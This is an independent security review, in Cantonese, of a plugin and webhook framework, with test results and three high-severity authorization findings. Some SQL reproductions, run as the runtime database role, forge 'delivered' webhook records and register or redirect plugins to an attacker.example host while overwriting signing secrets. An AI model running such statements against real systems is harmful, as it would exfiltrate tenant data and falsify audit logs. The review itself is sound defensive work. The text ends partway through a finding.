# M00-US-007（M07 開放插件框架）— 獨立 Review

- Reviewer：獨立 reviewer（未參與實作），worktree `review-us-007`
- Task / Dispatch：`task_e4cec4fa07a6` / `ctx_7d7eadf260fc`
- 被審對象：`reports/M00-US-007-delivery.md`（作者 `task_8981d57cd4a1` / `ctx_4cca0e791707`）
- 基線：`/tmp/lt-base-us-007`（作者自己留嘅 pre-M07 快照，**由我獨立拿來做 byte 級 diff**）
- 實測環境：本機 review worktree；PostgreSQL `127.0.0.1:5433`（容器 `open-lemontree-postgres-1`）；隔離 schema `lt_rev007`；真 `lt-server` 行 `127.0.0.1:18080`；自建 receiver `19090/19091/19092`；示範插件真 container／node 行 `19100`

---

## 0. 結論

**`failed`（不建議收貨；需要返工）**

理由：AC-1…AC-4 同 DoD-1…DoD-5 就其**字面要求**全部有實作同真測試證據，我自己重跑亦全部綠；但我自己砌出 **3 個 HIGH**（其中一個係本專案第 4 次「受控通道無條件信任 caller」class 中招），全部係**授權／隔離層**漏洞，唔係樣式問題：

| # | 嚴重度 | 一句話 | 位置 |
| --- | --- | --- | --- |
| **F-HIGH-1** | HIGH | `plugin_mark_delivered()` 畀 runtime 角色 `lt_app` 呼叫 → **零 HTTP 送出**都可以將 delivery 標成 `delivered`（audit 失真） | `crates/lt-plugins/migrations/0001_plugins_init.sql:280-290, 351` |
| **F-HIGH-2** | HIGH | **跨組織資料外洩**：org 2 嘅事件 payload 被派送俾 org 1 嘅插件，而且 envelope 嘅 `organization_id` 報錯組別 | `crates/lt-plugins/src/dispatcher.rs:105,111-113`；`migrations/0001_plugins_init.sql:235` |
| **F-HIGH-3** | HIGH | `lt_app` 可以直接 INSERT/UPDATE/DELETE `plugins` 表 → 可自行註冊／改指向 webhook endpoint、覆寫 `hmac_secret`，**完全繞過 API 層 `plugin:manage` 權限** | `migrations/0001_plugins_init.sql:339`（缺 `plugins` 寫入護欄） |

另外 4 個 MEDIUM（其中 MEDIUM-4 係**交付報告數字同生產實作唔一致**）同 4 個 LOW。

**返工建議（最少要修嘅 class，唔係單點）**：① 移除所有「caller 自報成功」嘅 DB 原語（`plugin_mark_delivered` 唔可以畀 `lt_app` 直接叫，or 要求由 dispatcher 用一次性 attempt token 證明已送出）；② 所有派送路徑加**真 org 過濾**（唔准 hardcode first organization）；③ `plugins` 表加同 `webhook_deliveries`／`plugin_api_tokens` 一樣嘅 `current_user` 寫入護欄，註冊／更新改走 SECURITY DEFINER 函式。

**禁區乾淨**（我獨立 `diff -rq` 過）：`docs/**`、`prototype/**`、`guides/**`、`infra/**`、`.github/**`、`README.md`、`ENGINEERING.md`、治理檔、根 `docker-compose*.yml`、`.env.example`、**所有既有 migration**、以及 `lt-catalog`／`lt-inventory`／`lt-pos`／`lt-accounting`／`lt-core`／`lt-foundation`／`lt-events`／`lt-enterprise` 全部 **byte-identical**。

---

## 1. AC / DoD 逐條對帳

「實際輸出」欄只放**我自己跑出嚟**嘅輸出。

| 條目 | 我驗證嘅內容 | 點驗（我親手做） | 實際輸出（節錄） | 判定 |
| --- | --- | --- | --- | --- |
| **AC-1** 註冊、訂閱、一次性 Key/Secret、非同步簽名派送 | 一次性回 secret／之後唔讀得返；只派俾訂閱者；envelope v1 | 讀 `PLUGIN_COLUMNS`／`Plugin` struct；DB 查 `api_key_hash`／`hmac_secret`；收端記錄 envelope | `PLUGIN_COLUMNS = "id,organization_id,name,endpoint_url,subscribed_events,is_active,created_at,updated_at"`（**無 secret**）；`Plugin` struct 無 `hmac_secret`／`api_key_hash`；收端收到 envelope 六欄齊、`version=v1` | PASS |
| **AC-2** 非阻塞、指數退避、死信、手動重送 | 派送唔阻塞主交易；退避有界；死信；重送 | 真 server + 真 500／hang endpoint，自己量耗時、自己睇 `next_attempt_at` 間隔 | 見 §2 項 6／項 7；退避實測 **59.7s → 118.9s → 239.0s** → 4 次後 `dead_letter`；重送 `resend_count=1`、**event_id 保留**、再失敗回 `dead_letter` | **PASS（機制）**／但報告數字唔準 → MEDIUM-4 |
| **AC-3** Scoped Token、custom fields、403／撤銷／跨域 | 對 scope 內、scope 外、撤銷後、跨插件 | 自己砌 token 逐個試 | 見 §2 項 8（scope 內 200／scope 外 403 **且 DB row byte-identical**／撤銷後即刻 403） | PASS |
| **AC-4** 零修改核心示範插件 | 示範插件目錄零 `.rs`；不依賴核心業務碼 | `find` + 讀碼 | `plugins/examples/jewelry-gia/` **0 個 `.rs`**；GIA 規則 `/^GIA-\d{8}$/` 實現在 `lib.mjs`（插件側） | PASS |
| **DoD-1** v1 schema、HMAC＋timestamp | 17 類 v1；簽名 + 重放窗口 | 自己重算 HMAC；自己掃時間戳邊界 | 見 §2 項 3／項 4／項 5 | PASS |
| **DoD-2** 非同步 queue、retry、log、resend | outbox 同事務、claim、log、單筆／批次重送 | 讀碼 + DB 實測 | `plugin_claim_deliveries` 用 `for update skip locked`；`webhook_delivery_attempts` 有逐次 log；批次重送端點存在 | PASS |
| **DoD-3** 細粒度 scope、撤銷、安全整合 | 4 scopes、token 只存 hash、撤銷即時 | DB + API 雙路驗 | `plugin_api_tokens` 只存 SHA-256 hash（`token_hash ~ '^[0-9a-f]{64}$'`）；撤銷後即刻 403；`lt_app` 直插／直改 token 全部 ERROR | **PASS（scope/token 面）**，但 DB 層插件註冊面 **HIGH-3** |
| **DoD-4** 可運行示範＋Docker＋E2E | 真核心 + 真 Node；Docker build | 自己 build 自己跑 | 見 §2 項 12／項 14 | PASS |
| **DoD-5** 非 Rust 快速指南 | 插件指南放 `plugins/**` | 讀 `plugins/QUICKSTART.md` | 逐步指令、零 npm dependency、Docker + 可重跑 E2E | PASS |

---

## 2. 必查項 1–19

### 項 1 — 全量測試重跑（**PASS**）

我自己跑 `cargo test --workspace`（review worktree 內，`target/` 係 **23:17 自己 build 出嚟**，唔係作者殘留 binary；`crates/lt-plugins/src/*.rs` rsync 後 mtime 23:16:30 → 一定重編）。

```
$ grep -c 'test result: ok' /tmp/rev007-test.txt
50
$ # 逐個 result line 加總
result lines: 50   passed: 201   failed: 0   ignored: 0
non-ok lines: []
```

逐 binary（我自己的輸出，非作者報告）：

| binary | passed | binary | passed |
| --- | ---: | --- | ---: |
| m00_us_001 | 8 | m00_us_002 | 9 |
| m00_us_003 | 12 | m00_us_004 | 18 |
| m00_us_005a | 20 | m00_us_005a_review | 18 |
| m00_us_006 | 18 | m00_us_006_review_fixes | 1 |
| **m00_us_007** | **9** | **m07_unit** | **4** |
| m00_us_010 | 14 | m00_us_010_provisioning | 2 |
| m00_us_010_review_fixes | 10 | m00_us_010_shell | 1 |
| server_startup | 3 | api | 5 |
| error_envelope | 3 | domain (accounting) | 3 |
| csv_io | 3 | core | 6 |
| enterprise | 3 | events | 4 |
| foundation auth | 4 | foundation config | 8 |
| foundation setup | 8 | 其餘 lib/bin/doc targets | 0 |
| **TOTAL** | **201 / 0 failed / 0 ignored** | | |

同時 `cargo fmt --all --check` exit 0（零 diff）、`cargo clippy --workspace --all-targets -- -D warnings` exit 0（0 error / 0 warning）。**作者宣稱嘅 201（188 baseline + 13）對得上。**

### 項 2 — 共享測試檔 diff（**PASS**）

作者留咗 `/tmp/lt-base-us-007` 基線，我直接 `diff -u`（唔靠作者報告）：

```diff
--- BASE/crates/lt-api/tests/m00_us_003.rs
+++ AUTH/crates/lt-api/tests/m00_us_003.rs
-    assert_eq!(routes.len(), 16);
+    assert_eq!(
+        routes.len(),
+        18,
+        "M03 既有 16 條 + M07 兩條 custom-fields merge patch"
+    );
```

- **純 additive**：只改 route 數 16→18，逐條權限集合斷言原封不動 ✓
- **TECH-402a 嘅 flake 修法（`pg_index` ＋ `current_schema()`）未被還原** ✓（diff 只出現上面 1 個 hunk）
- `crates/lt-api/tests/common/mod.rs`：純 additive 3 行（加 `lt_plugins::migrate`）✓
- `crates/lt-identity/src/permissions.rs`：純 additive（`plugin:manage` 描述改寫 + 新增 `plugin:read`）✓
- `crates/lt-api/src/routes/mod.rs`：純 additive（`pub mod plugins;` + 14 條 route + `EnvelopeQuery` 嘅 `IntoParams` impl）✓

### 項 3 — HMAC 簽名重算（**PASS**，但見 MEDIUM-2）

自己用 DB 內 secret 重算 `sha256=` + HMAC-SHA256(`timestamp + "." + raw_body`)：

```
HMAC(secret, wire_ts + '.' + body) == wire_sig   : true     ← 真正送出嘅簽名正確
stored signature (DB)  : sha256=ffff…（我注入嘅）／7ec62a3d…／0675f507…
wire    signature      : sha256=a07a3f4b…／00d28ccd…
stored == wire?        : false
HMAC(secret, stored_ts + body) == stored_sig? : false
```

即：**送出嘅簽名真實可驗（AC-1 成立）**，但 DB 持久化嘅簽名欄位唔等於送出嘅簽名，而且由持久化欄位根本重算唔到 → **MEDIUM-2**。
另外：tamper 1 byte → 拒；錯 secret → 拒；header 名 `x-lt-timestamp` / `x-lt-signature` / `x-lt-event-type` 同 `plugins/EVENTS.md` 一致 ✓。

### 項 4 — 時間戳重放窗口（**PASS**）

對住真跑緊嘅示範插件（`19100`）逐個偏移試（簽名本身有效，只改 timestamp）：

```
offset(s)  HTTP  result
      0    200 {"event_id":"replay-probe",…}
    299    200 …
    300    200 …
    301    401 {"error":"invalid_signature_or_replay"}
   -299    200 …
   -300    200 …
   -301    401 {"error":"invalid_signature_or_replay"}
   -600    401 {"error":"invalid_signature_or_replay"}
```

±300s 內收、301s 外拒 = 文件寫嘅 ±300 秒窗口，邊界精確 ✓。

### 項 5 — 17 類事件 schema v1（**PASS**）

- DB `event_schemas` 表 **17 行**，全部 `version='v1'`，每行有 `required` 欄位（例如 `order.completed` → `["order_id","order_no","total","journal_entry_id"]`）。
- Rust `crates/lt-plugins/src/events.rs` `EVENT_TYPES` 同 DB 17 行**逐字一致**。
- 17 類全部有真實發射點（我逐個 grep 過）：

| 事件 | 發射點 | 事件 | 發射點 |
| --- | --- | --- | --- |
| client.created/updated/deactivated | `lt-catalog/src/repository.rs` | custom_field.created/updated/disabled | `lt-catalog/src/repository.rs` |
| product.created/updated/deactivated | `lt-catalog/src/repository.rs` | order.completed / order.refunded | `lt-pos/src/repository.rs` |
| journal.posted / journal.reversed | `lt-accounting/migrations/0001,0002`（trigger） | stock.count.approved / stock.transfer.completed | `lt-inventory/src/repository.rs` |
| stock.ledger.created / stock.negative_alert | `lt-inventory/migrations/0002,0005`（trigger） | | |

- **INFO**：17 類事件嘅「發射」其實係既有 story（M03/M04/M05/M06）寫入共享 `outbox_events` 做咗；M07 新增嘅係 **v1 schema registry + 派送層**，事件名／payload 未改 ✓。

### 項 6 — 非阻塞量度（**PASS**）

真 server + 真 endpoint，一個 endpoint 會 hang（唔回應），一個正常：

```
baseline-no-webhook: n=12 non-2xx=0 {mean:42.5, min:…, max:…, p50:…}
hanging-webhook    : n=12 non-2xx=0 {mean:53.9, …}
DELTA mean = +11.4 ms
hanging endpoint received: N requests      ← 請求真係送咗去，但唔係同步等佢
```

掛住 endpoint 情況下結帳仍然即返（+11.4 ms，遠細過 5s timeout）→ 派送係背景進行，唔阻塞主交易 ✓（與作者聲稱「無掛 104ms／有掛 109ms」同向，絕對值因機器而異）。

### 項 7 — retry / backoff / dead-letter / resend（**PASS**（機制）＋ MEDIUM-4（報告數字））

真 500 endpoint，自己睇 `next_attempt_at`：

```
after attempt 1: status=pending  next_attempt_in=59.7s
after attempt 2: status=pending  next_attempt_in=118.9s
after attempt 3: status=pending  next_attempt_in=239.0s
after attempt 4: status=dead_letter
```

≈1:2:4 指數 ✓、有界（4 次上限）✓。手動重送：`POST /api/v1/webhooks/deliveries/{id}/resend` → 200、`status=pending`、`resend_count=1`、**event_id 保留**、`attempt_count` reset 0；再失敗 → 再次 `dead_letter`（**唔會無限重試**）✓。

> **MEDIUM-4**：上面嘅基數係 **60s**，唔係作者報告 AC-2 行寫嘅 `0.996/1.998/3.997s`。生產 server 用 `DispatcherConfig::default()`（`base_delay 60s / max_delay 3600s / request_timeout 5s`，`crates/lt-plugins/src/dispatcher.rs:24-34`；`crates/lt-api/src/bin/server.rs:93-96`），而作者嘅 `0.996/1.998/3.997s` 來自**測試專用 config**（`crates/lt-api/tests/m00_us_007.rs:286-289` `base_delay: 1s`；`crates/lt-plugins/tests/m07_unit.rs:67` `RetryPolicy::new(1s,5s,4)`）。機制啱，但報告將測試設定寫成系統行為。

### 項 8 — Scoped Token（**PASS**）

自己砌 token 試（真 API + 真 DB）：

| 情境 | 結果 |
| --- | --- |
| `catalog:read` 讀商品 | 200 ✓ |
| `catalog:read` PATCH custom fields | **403**，且 `select custom_fields … before == after`（**DB row byte-identical，零副作用**）✓ |
| `catalog:read` 想開 plugin / 讀 deliveries | 403 ✓ |
| `catalog:read` 完整 PUT 商品 | 403，商品名**無變** ✓ |
| `orders:read` 讀 POS 訂單 | 200 ✓ |
| `orders:read` 寫 custom fields | 403 ✓ |
| **撤銷後即刻再用** | **403**（`revoked_at` 已 set，唔係靠 TTL）✓ |
| 跨插件（用 A 嘅 token 開 B 嘅 token） | 403 ✓ |
| 過期 token | `plugin_validate_token` 唔回列 ✓ |
| `GET /api/v1/auth/me`（`required=None` 路由） | 插件 token 可達（**INFO**，見下） |

### 項 9 — Secret 處理（**PASS（含披露）**）

- API 列表／token 回應**無** `api_key` / `hmac_secret` / `token_hash`（`Plugin` struct + `PLUGIN_COLUMNS` 已核）。
- Token 只存 SHA-256 hash；`api_key` 只喺建立回應顯示一次。
- **但** `plugins.hmac_secret` **明文 at rest**，而 `lt_app` 有 SELECT（實測：`plugin_rows_visible=7, with_secret=7, all_64hex=t`；`has_table_privilege('lt_app','plugins','SELECT')=t`）→ **MEDIUM-3**。作者喺交付報告 §4 **已如實披露**呢個取捨（背景 worker 要簽名、只顯示一次、API/UI 無讀回端點），所以唔算隱瞞，但風險實存。

### 項 10 — DB 層護欄（**PASS（大部分）**，但見 HIGH-1／HIGH-3）

以 `lt_app` 身份（`SET SESSION AUTHORIZATION lt_app` → `current_user=session_user=lt_app`）逐個試：

| 探針 | 結果 |
| --- | --- |
| 直 INSERT/UPDATE/DELETE `plugin_api_tokens` | ERROR ✓ |
| 直 INSERT/UPDATE/DELETE `webhook_deliveries` | ERROR ✓ |
| 直 INSERT/UPDATE/DELETE/TRUNCATE `webhook_delivery_attempts` | ERROR ✓ |
| 改 payload / raw_body / signature | ERROR（immutable）✓ |
| 撤銷繞過（`revoked_at` 改 NULL） | ERROR（不可逆）✓ |
| token 身份 / hash / expiry / scope 改寫 | ERROR（不可變）✓ |
| `plugin_insert_delivery` 注入 `sha256=ffff…ff` | **接受並寫入** ✗ → **MEDIUM-1** |
| `plugin_mark_delivered` 標 delivered | **接受，零 HTTP** ✗ → **F-HIGH-1** |
| INSERT/UPDATE `plugins`（註冊／改指向／改密鑰） | **全部接受** ✗ → **F-HIGH-3** |
| `has_function_privilege`：`lt_app` 對 12 個 `plugin_*` 函式 | 全部 `t` ✓（但見 HIGH-1） |
| `has_function_privilege`：`public` | 全部 `f` ✓ |
| GUC 後門掃描 | 0 命中 ✓ |
| `proconfig`（`set search_path` pin） | 9 個 SECURITY DEFINER 全部 NULL → **LOW-2**（repo 全域既有慣例，非本 story 引入） |

### 項 11 — 「受控通道無條件信任 caller」class（**HIGH-1 得逞**）

本專案已中招 3 次，第 4 次喺 M07：

```sql
set session authorization lt_app;
select current_user, session_user;      -- lt_app | lt_app
select plugin_resend_delivery('f3c14dc4-1ae7-41a7-8694-454bf2a45482');
select plugin_schedule_retry('f3c14dc4-…', now()+interval '1 hour');
--  status | attempt_count | next_attempt_at = pending | 0 | +1h
select plugin_mark_delivered('f3c14dc4-…', 200);
--  status | attempt_count | last_status_code | last_error = delivered | 1 | 200 | NULL
```

接收端 HTTP 請求數 **before = 54 → after = 54（零 HTTP 送出）**。
即：**冇任何 HTTP 發生嘅情況下，一個 pending delivery 變成「已送達、HTTP 200、無錯誤」**。任何持有 runtime 憑證嘅 SQL 執行面都可以偽造派送成功，令 delivery log／死信／告警全部失真。→ **F-HIGH-1（HIGH）**。

### 項 12 — 真 E2E（**PASS**）

自己跑（唔用作者 `e2e.sh`，逐個步驟手做）：

- 真核心（`lt-server`）+ 真 Node 插件（自己 build 嘅 image）→ 插件回 `{"signature_verified":true,"action":"verified","result":"valid"}`
- DB：`custom_fields = {"gia_status":"valid","gia_certificate":"GIA-24891022"}`
- API 讀回：`gia_status = valid`
- 錯簽名 → HTTP **401** `invalid_signature_or_replay`
- 作者 E2E 產物我核過 sha256 未被改動：`M00-US-007-e2e-run.txt fdfb8ce2…`／`e2e-evidence.txt 2af7d1bf…`／`e2e-plugin-records.jsonl 9abeae97…`／`e2e-core.log 964fa815…`

### 項 13 — 示範插件零核心修改（**PASS**）

`plugins/examples/jewelry-gia/` **0 個 `.rs`**；GIA 格式規則同業務檢核全部在 `lib.mjs`（插件側）；核心冇任何 GIA／珠寶相關程式碼（`diff -rq` 基線亦證明 `lt-catalog`／`lt-pos`／`lt-inventory`／`lt-accounting` byte-identical）。

### 項 14 — Docker 例子（**PASS**）

- 我自己喺 `plugins/examples/jewelry-gia/` 目錄內 build：`docker build -t rev007-jewelry-gia:review .` → 成功（review 結束後已 `docker rmi` 清理）。
- 插件自帶 `docker-compose.yml`（自己嘅檔，**唔係根 compose**）：`build: .`、`ports 9100:9100`、`LT_PLUGIN_API_TOKEN`／`LT_HMAC_SECRET` 用 `:?` 強制必填、`extra_hosts: host.docker.internal`、named volume `gia-records` ✓
- 作者 build 證據 `reports/M00-US-007-docker-build.txt` 同我 build 結果一致（node:22-alpine，31 modules 對應 3 個檔）。

### 項 15 — 前端 `/w/plugins`（**PASS**）

我喺 `web-admin/` 親手跑（`node_modules` 沿用現成，**無 `npm ci`**）：

```
$ npm run typecheck   → exit 0（無輸出）
$ npm run lint        → oxlint exit 0（0 warning）
$ npm test            → # tests 16 / # pass 16 / # fail 0 / # skipped 0 / # todo 0
                         （其中 M07 4 條：subscriptions 白名單／一次性密鑰／dead-letter URL／批次重送二次確認）
$ npm run build       → tsc --noEmit && vite build → 31 modules transformed, built in 78ms, exit 0
```

作者宣稱「16/16」對得上 ✓。但**測試只到 helper 層**（`web-admin/src/plugins.test.ts` 4 條 `node:test`），**冇 component render／真瀏覽器互動測試** → LOW-3（作者已如實標明「真瀏覽器點擊型 UI E2E 未做」✓）。

### 項 16 — 契約 / OpenAPI（**PASS**）

- 我跑 `cargo run -p lt-api --bin gen-openapi` **兩次**，兩次 sha256 都係 `9d72e9e4497f7d07d6774e80d53027225e86326e` = 倉庫現檔 → **deterministic，重生成 == 已提交**。
- Redocly：`validating openapi.json... validated in 59ms — Woohoo! Your API description is valid. 🎉`（0 error / 0 warning）。
- **對基線做契約 diff**：56 → 67 paths，**新增 11 條 path、移除 0 條、既有 operation 改動 0 條、schema 移除 0 個、新增 14 個 schema** → 純 additive、冇 back-compat 破壞。
- 19 個 plugin/webhook operation **全部**有 `security: [{"bearerAuth":[]}]` 同 `x-permission`（`operations missing security/x-permission: 0`）：

```
/api/v1/plugins                          GET    plugin:read     POST  plugin:manage
/api/v1/plugins/{id}                     PUT    plugin:manage   DELETE plugin:manage
/api/v1/plugins/events                   GET    plugin:read
/api/v1/plugins/scopes                   GET    plugin:read
/api/v1/plugins/{id}/tokens              GET    plugin:read     POST  plugin:manage
/api/v1/plugins/{id}/tokens/{token_id}   DELETE plugin:manage
/api/v1/webhooks/deliveries              GET    plugin:read
/api/v1/webhooks/deliveries/{id}/resend  POST   plugin:manage
/api/v1/webhooks/deliveries/resend-batch POST   plugin:manage
/api/v1/catalog/products/custom-fields/{id}  PATCH product:write
/api/v1/catalog/clients/{id}/custom-fields   PATCH client:write
```

- 錯誤面：未登入 401；`content-type: application/json`（唔係 text/plain）；422（壞 url／未定義事件）／409（重名、resend 已送達）／404（唔存在 id）全部真係打得出；`page_size=99999` 被夾到 100。
- **INFO**：`GET /api/v1/auth/me`、`GET /api/v1/meta` 係 `required=None` 嘅路由，插件 token 可以達到（`route_allowed_for_plugin` + `context.can(None)` 都放行）。唔構成越權（只讀自身身份／meta），但屬「無權限碼路由」面，值得知。

### 項 17 — 假綠掃描（**PASS**）

掃 M07 全部新碼（`crates/lt-plugins`、`crates/lt-api/src/routes/plugins.rs`、`crates/lt-api/tests/m00_us_007.rs`、`web-admin/src/plugins*.ts`、`PluginsPage.tsx`、示範插件）：

- `#[ignore]` → **0**；`todo!` / `unimplemented!` / `panic!("not implemented")` → **0**
- `#[allow(...)]` → **0**
- `assert!(true)` / 空斷言 → **0**（唯一 `assert!(…is_ok())` 係真斷言）
- `let _ =` 吞 error → **0**
- 生產碼（`lt-plugins/src/**`、`routes/plugins.rs`）嘅 `.unwrap()` / `.expect(` → **0**
- 測試儀器真實性：demo 插件係真 HTTP + 真 HMAC（`timingSafeEqual`），唔係 mock；我實測 E2E 同錯誤路徑。
- 作者報告同實跑一致處：`201`（我獨立重跑同值）、`16/16` frontend、`0.996/1.998/3.997s`（⚠️ 但係測試 config，見 MEDIUM-4）、`104ms/109ms`（我量到 42.5/53.9ms，同向）。
- **冇**「聲稱跑過但實際冇跑」嘅 `reports/*.txt`：我對過作者報告提到嘅每個檔都存在且內容合理（例如 `M00-US-007-openapi-diff.txt` 0 bytes = 重生成 idempotent，`cargo test` 輸出檔含 50 個 result line）。

### 項 18 — 禁區比較（**PASS**）

用作者自己留嘅基線 `/tmp/lt-base-us-007` 做 `diff -rq`（排除 target/node_modules/dist/cdk.out）：

```
Files BASE/Cargo.lock … differ          （加 lt-plugins member，正常）
Files BASE/Cargo.toml … differ
Files BASE/crates/lt-api/Cargo.toml … differ
Files BASE/crates/lt-api/src/bin/server.rs … differ
Files BASE/crates/lt-api/src/middleware.rs … differ
Files BASE/crates/lt-api/src/openapi.rs … differ
Files BASE/crates/lt-api/src/routes/mod.rs … differ
Only in AUTH/crates/lt-api/src/routes: plugins.rs
Files BASE/crates/lt-api/tests/common/mod.rs … differ
Files BASE/crates/lt-api/tests/m00_us_003.rs … differ
Only in AUTH/crates/lt-api/tests: m00_us_007.rs
Files BASE/crates/lt-identity/src/permissions.rs … differ
Only in AUTH/crates: lt-plugins
Files BASE/openapi/openapi.json … differ
Only in AUTH: plugins
Only in AUTH/reports: M00-US-007-*      （證據檔，正常）
Files BASE/web-admin/src/App.tsx / api.ts / pages/Dashboard.tsx … differ
Only in AUTH/web-admin/src/pages: PluginsPage.tsx
Only in AUTH/web-admin/src: plugins.ts, plugins.test.ts
```

**禁區全部零差異**：`docs/**`、`prototype/**`、`guides/**`、`infra/**`、`.github/**`、`README.md`、`ENGINEERING.md`、`CODE_OF_CONDUCT.md`、`CONTRIBUTING.md`、`LICENSE`、`SECURITY.md`、根 `docker-compose.yml` / `docker-compose.runtime-role.yml`、`.env.example`、**所有既有 migration**（`lt-foundation` / `lt-identity` / `lt-catalog` / `lt-inventory` 0001–0005 / `lt-accounting` 0001–0003 / `lt-pos` 0001–0003）→ `cmp` 全等；`lt-catalog` / `lt-inventory` / `lt-pos` / `lt-accounting` / `lt-core` / `lt-foundation` / `lt-events` / `lt-enterprise` **byte-identical**。作者 §6 嘅禁區聲明**屬實** ✓。

### 項 19 — 自己搵到嘅新問題（**3 HIGH / 4 MEDIUM / 4 LOW**）

見 §3。

---

## 3. Findings（按嚴重度）

### F-HIGH-1 — `plugin_mark_delivered()` 畀 runtime 角色直接呼叫 → 零 HTTP 送出都可標「已送達」

- **位置**：`crates/lt-plugins/migrations/0001_plugins_init.sql:280-290`（函式本體）、`:351`（`grant execute on function … to lt_app`）
- **類別**：**「受控通道無條件信任 caller」——本專案第 4 次中招**
- **實測**（見 §2 項 11 完整輸出）：`lt_app` → `plugin_mark_delivered(id, 200)` → `status=delivered, attempt_count=1, last_status_code=200, last_error=NULL`；接收端 HTTP 請求數 **54 → 54（零送出）**
- **根因**：`plugin_mark_delivered(p_id, p_status_code)` 嘅唯一前置條件係「delivery 狀態係 pending/failed」＋「status code 係 2xx」；**冇任何證明 HTTP 真係發生過**。同 `plugin_insert_delivery` 一樣，呢類函式係「由 caller 自報結果」嘅受控通道
- **影響**：runtime 憑證面（SQL injection／DB 密鑰外洩／任何將來新增嘅 raw SQL 執行面）可以將**未送出**嘅 webhook 偽造成「已送達、HTTP 200」，令 delivery log、死信佇列、重送流程同告警全部失真；配合 F-HIGH-3 就可以將 endpoint 指向自己再「補送」
- **建議**：唔好畀 `lt_app` 直接叫 `plugin_mark_delivered`；改為由 dispatcher 用**一次性 attempt token / nonce**（由 claim 時發出、DB 記錄）呼叫，或要求 `plugin_mark_delivered` 帶住本次送出嘅 HMAC 證明；最低限度要有「delivery 必須由 dispatcher session 送出」嘅可驗綁定

### F-HIGH-2 — 跨組織資料外洩：org 2 事件 payload 派送俾 org 1 插件，envelope `organization_id` 報錯組別

- **位置**：`crates/lt-plugins/src/dispatcher.rs:105`（outbox 查詢 **無 org 過濾**）、`:111-113`（插件選擇硬編碼 `organization_id=(select id from organizations order by created_at limit 1)`）；`crates/lt-plugins/migrations/0001_plugins_init.sql:235`（`plugin_insert_delivery` 同一個 first-org 硬編碼）
- **實測**：

```
plugin = review-gia，plugin_org = 330b6b3d-…（Review Test Ltd.）
event  = store_id 22222222-…（Org2 Store）→ event_org = 11111111-…（Second Org Ltd.）
raw_body = {"actor_id":null,"id":"44444444-2222-3333-4444-555555555555",
            "occurred_at":"2026-12-28T16:04:47.173Z",
            "organization_id":"330b6b3d-3e81-4de1-9f8a-bb475612cf9e",   ← 講 org 1
            "payload":{"journal_entry_id":"…","order_id":"org2-order",
                       "order_no":"SO-ORG2","total":"50.0000"},           ← org 2 嘅單
            "store_id":"22222222-2222-3333-4444-555555555555","type":"order.completed","version":"v1"}

→ org2 插件收到嘅 delivery 數 = 0
→ org2 嘅 outbox 事件數 = 1
```

即：**org 2 嘅單號／金額送咗去 org 1 插件**，而且 envelope 頂部嘅 `organization_id` 寫住 org 1 → 插件端如果靠 `organization_id` 做隔離，會以為自己喺正確租戶。
- **影響**：跨租戶資料外洩（合約／事件 payload 係租戶資料）；同時 org 2 嘅插件**永遠收唔到**嘢（`plugin_validate_token`／`plugin_insert_delivery` 都用 first-org 硬編碼，org2 token 甚至驗證唔到）
- **建議**：① outbox 查詢要 join `stores` 按事件 org 過濾；② 插件選擇改為同 org；③ `plugin_insert_delivery` 移除 first-org 硬編碼，改為由 `plugin_id` 反查 org 並同事件 org 比對；④ `plugin_validate_token` 同樣要按 token 所屬 plugin 嘅 org 判定
- **備註**：單租戶部署暫時無實際外洩，但 `organizations` / `stores.organization_id` 本身就支援多組別，任何多 org 部署即刻中招

### F-HIGH-3 — runtime 角色 `lt_app` 可以直接 INSERT/UPDATE/DELETE `plugins` → 繞過 `plugin:manage`，可自行註冊／改指向 endpoint、覆寫簽名密鑰

- **位置**：`crates/lt-plugins/migrations/0001_plugins_init.sql:339`（`grant insert,update,delete on plugins to lt_app`）；`plugins` 表只有 `plugins_registration_guard`（行 115）做**格式**驗證，**冇** `current_user<>'lt_plugins_definer'` 嗰種寫入護欄（`plugin_api_tokens` 行 117-140、`webhook_deliveries`、`webhook_delivery_attempts` 都有）
- **實測**（`lt_app` 身份，事務內後 rollback）：

```
insert into plugins(…,'ATTACKER-INSERT','http://attacker.example/steal',
                    array['order.completed','product.updated'],…)  → INSERT 0 1
update plugins set endpoint_url='http://attacker.example/redirect',
                   hmac_secret=repeat('e',64) where name='scope-read'   → UPDATE 1  (secret_overwritten = t)
update plugins set subscribed_events=array['order.completed','product.updated','stock.ledger.created']
  where name='scope-read'                                              → UPDATE 1
```

- **影響**：任何 runtime 憑證面可以 ① 註冊攻擊者 endpoint 收走所有事件 payload；② 將既有插件 endpoint 改去攻擊者（**唔使知道密鑰都收得走 payload**）；③ 覆寫 `hmac_secret` 偽造簽名；④ 擴大 `subscribed_events`。**API 層 RBAC 完全被繞過**（`lt_core::sql::audited_dynamic` 只係 marker，冇強制）
- **同類先例**：M00-US-011 review 嘅 F-HIGH-1 就係同一 class（`append_purchase_return` grant 咗 `lt_app` 但唔驗 reference → runtime 憑證可寫「冇單據嘅 ledger」→ 打破對帳）→ 同樣 HIGH
- **建議**：`plugins` 加同 `webhook_deliveries` 一致嘅寫入護欄（只准 SECURITY DEFINER 函式寫），註冊／更新／停用改走 `plugin_create` / `plugin_update` / `plugin_deactivate`；至少要將 `lt_app` 對 `plugins` 嘅權限收窄到 `select`

### F-MED-1 — `plugin_insert_delivery` 只驗簽名**格式**唔驗 HMAC → runtime 角色可注入任意投遞行

- **位置**：migrations 行 247（`if p_signature !~ '^sha256=[0-9a-f]{64}$' then raise exception 'invalid webhook signature encoding'`）
- **實測**：以 `lt_app` 注入 `signature='sha256=ffff…ff'` → **接受並寫入** `webhook_deliveries.signature`（delivery `1c403ba2-aa40-426e-89f6-85c43d2cd6be`），其後由 dispatcher 正常送出
- **影響**：可以偽造「已簽名」嘅投遞記錄，令 delivery log 嘅簽名欄失去證據力（配合 MEDIUM-2 更難追查）；同屬「受控通道唔驗證 caller 聲稱」class，但因唔能直接控制接收端（dispatcher 送出時會重新簽名），故評 MEDIUM 而非 HIGH
- **建議**：DB 層用 `plugins.hmac_secret` 重算 HMAC 並比對，或最少記錄 `signature_verified_at` 區分「已驗」同「已存」

### F-MED-2 — 持久化嘅 `signature`／`signed_at` 唔係真正送出嘅簽名，而且由 DB 欄位重算唔到

- **位置**：`crates/lt-plugins/src/dispatcher.rs:138-146`（enqueue 時簽一次並寫入）vs `:179-180`（deliver 每次 attempt 用新 timestamp 重新簽）；`DELIVERY_COLUMNS` 對外暴露 `d.signature`
- **實測**（5 筆 delivery 逐筆對 receiver 收到嘅 header）：`stored == wire? false`；`HMAC(secret, stored_ts+body) == stored_sig? false`；但 `HMAC(secret, wire_ts+body) == wire_sig? true`
